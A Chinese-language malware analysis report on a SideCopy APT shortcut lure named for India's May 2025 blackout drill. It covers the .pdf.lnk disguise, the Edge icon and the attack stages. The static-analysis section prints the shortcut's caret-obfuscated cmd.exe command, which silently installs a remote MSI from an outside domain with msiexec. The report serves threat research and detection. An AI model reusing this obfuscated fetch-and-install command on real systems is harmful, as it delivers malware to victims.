# [sample] APT_SideCopy_2025May_IndiaBlackoutDrillLNK_90118833（2025-05-07 南亚 SideCopy APT 借印度全国民防停电演习投递脱字符混淆 msiexec 快捷方式）

* **攻击类型**：APT 定向鱼叉式网络钓鱼与快捷方式载荷投递（借实时地缘演习热点命名 + Microsoft Edge PDF 图标与双扩展名视觉伪装 + Windows 命令行脱字符 `^` 逐字混淆驱动 `cmd.exe` 调用 `msiexec.exe` 静默安装远端 MSI）
* **活跃时间与地区**：2025-05-07（MalwareBazaar 首次捕获，情报记录同日恰逢印度全国民防停电演习“Operation Abhyaas”） · 印度 / 南亚防务与公务目标 · 单样本大小 `2,151` 字节
* **涉事软件与样本**：
  * **恶意家族与投递载体**：`SideCopy-APT` / Windows 快捷方式（`.lnk`，MalwareBazaar 原始交付文件名记录：`Blackout-Rehearsal-Plan.pdf.lnk`；内部 ShellLink 描述字符串：`Blackout   Rehearsal   Plan`）
  * **图标伪装与调用链**：图标引用 `%ProgramFiles%\Microsoft\Edge\Application\msedge[.]exe`（本地解析记录 `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`）；目标指向 `C:\Windows\System32\cmd[.]exe` 派生 `msiexec.exe /q /i`
  * **远端载荷托管 URL**：`hxxps://gchindia[.]com/lib/pdf/Blackout-Rehearsal-Plan/wins/`
  * **构建环境残留标识**：字节片段含 `team-alpha` 与本地安全标识符 `S-1-5-21-3891014598-3777235882-1531087752-1001`
  * **实样 SHA-256 与本地样本总库路径**：`9011883354aecb42135e1793f2b7f4329e97a4df84e072769301c13fb310464e`（原始归档包 SHA-256：`bd1812857846bfddc0ba972a61154cb9fcd72c79fa8e3502b687d26015880a43`；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-APT_9011883354ae_9011883354aecb42135e1793f2b7f4329e97a4df84e072769301c13fb310464e.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-APT_9011883354aecb42.lnk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：地缘热点即时武器化与鱼叉投递

* **行为序列与强迫交互**：
  1. 2025 年 5 月 7 日印度全国实施民防停电模拟演习（Operation Abhyaas）期间，外部情报将本样本关联至南亚 `SideCopy` APT 行动，攻击者紧贴当日热点向目标投递以《停电演习预案》为主题的鱼叉诱饵 `Blackout-Rehearsal-Plan.pdf.lnk`（2,151 字节）。
  2. 攻击者同时启用仿冒印度本土机构风格的托管路径 `gchindia[.]com/lib/pdf/Blackout-Rehearsal-Plan/wins/` 作为远端载荷分发节点（注：演习时间线及 SideCopy 组织归属为外部威胁情报关联信息，非 `.lnk` 单体字节自身直接自证）。
* **真实诱骗原话 / 界面文案**：

> **【样本投递文件名与快捷方式描述文本（英文原文与中文直译）】**
> * 交付文件名（MalwareBazaar 记录）：`"Blackout-Rehearsal-Plan.pdf.lnk"`（停电演习预案 PDF 快捷方式）
> * 快捷方式内部描述（LNK UTF-16 字节实测）：`"Blackout   Rehearsal   Plan"`（停电演习预案）

#### 阶段 2：Edge PDF 图标借用与双扩展名视觉欺骗

* **行为序列与强迫交互**：
  1. 该快捷方式在图标位置字段中指向 `%ProgramFiles%\Microsoft\Edge\Application\msedge.exe`（同时嵌入路径 `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`），使系统资源管理器在未显式展开扩展名时将其渲染为 Microsoft Edge PDF 阅读器关联文档图标。
  2. 结合 `.pdf.lnk` 双扩展名命名，Windows 默认隐藏已知 `.lnk` 后缀后，界面上呈现为 `Blackout-Rehearsal-Plan.pdf`，诱导收件人将其误认为官方下发的防空停电演习 PDF 文件而直接双击打开。
* **真实诱骗原话 / 界面文案**：原文未披露邮件正文话术；端内视觉欺骗仅依赖 `msedge.exe` 图标与文件标题。

#### 阶段 3：`cmd.exe` 脱字符 `^` 逐字解混淆与 `msiexec` 静默远端拉取

* **行为序列与强迫交互**：
  1. 受害者双击快捷方式后，ShellLink 目标直指 `C:\Windows\System32\cmd.exe`，并在命令行参数中对几乎每一个可打印字符插入 Windows 批处理转义符 `^`（脱字符），将 `msiexec.exe /q /i` 与远端 HTTPS 地址彻底打散以规避静态字符串匹配和正则提取。
  2. `cmd.exe` 启动解析命令行时会自动剥离所有 `^` 转义符，还原出完整指令 `msiexec.exe /q /i https://gchindia[.]com/lib/pdf/Blackout-Rehearsal-Plan/wins/`，从而以 `/q`（无界面静默模式）向远端服务器发起安装包拉取请求。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面弹窗文案（`/q` 静默参数旨在避免弹出安装向导）。

#### 阶段 4：静默下载并安装远端 MSI 载荷

* **行为序列与强迫交互**：
  1. `msiexec.exe` 直接从 `hxxps://gchindia[.]com/lib/pdf/Blackout-Rehearsal-Plan/wins/` 下载远端恶意 `.msi` 安装包并在受害主机后台静默执行安装（同日捕获的关联停电演习 MSI 样本为 `BlackoutRehearsalPlan.msi`）。
  2. 静态样本中未内嵌二阶段载荷本身，二阶段具体后渗透动作依赖远端服务器下发的 MSI 响应决定。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **ShellLink（`90118833...lnk`，2,151 字节）实测提取的脱字符混淆命令行与路径特征**：
   * **相对目标路径**：`..\..\..\..\Windows\System32\cmd.exe`
   * **快捷方式描述**：`Blackout   Rehearsal   Plan`
   * **命令行参数（已对域名做脱敏防误触处理）**：
     ```text
     /c m^s^i^e^x^e^c.exe /q /i h^t^t^p^s^:^/^/^g^c^h^i^n^d^i^a^.^c^o^m^/^l^i^b^/^p^d^f^/^B^l^a^c^k^o^u^t^-^R^e^h^e^a^r^s^a^l^-^P^l^a^n^/^w^i^n^s^/
     ```
   * **图标位置字段**：`%ProgramFiles%\Microsoft\Edge\Application\msedge.exe`（并见 `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`）
   * **环境指纹残留**：LNK 跟踪数据区段包含生成主机/机器名片段 `team-alpha` 与本地安全标识符 `S-1-5-21-3891014598-3777235882-1531087752-1001`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无专门针对本单样本的公开网页报告（同家族攻击脉络与关联事件参见：[SideCopy 仿冒防务通知借双扩展名文档图标 LNK 投放远控木马](./%5BAPT%5D%20SideCopy%E4%BB%BF%E5%86%92%E9%98%B2%E5%8A%A1%E9%80%9A%E7%9F%A5%E5%80%9F%E5%8F%8C%E6%89%A9%E5%B1%95%E5%90%8D%E6%96%87%E6%A1%A3%E5%9B%BE%E6%A0%87LNK%E6%8A%95%E6%94%BE%E8%BF%9C%E6%8E%A7%E6%9C%A8%E9%A9%AC.md)）
* **真实下载样本**（来源池：MalwareBazaar）：
  * `SideCopy-APT`（`Blackout-Rehearsal-Plan.pdf.lnk`）| SHA-256: `9011883354aecb42135e1793f2b7f4329e97a4df84e072769301c13fb310464e` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-APT_9011883354ae_9011883354aecb42135e1793f2b7f4329e97a4df84e072769301c13fb310464e.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-APT_9011883354aecb42.lnk`
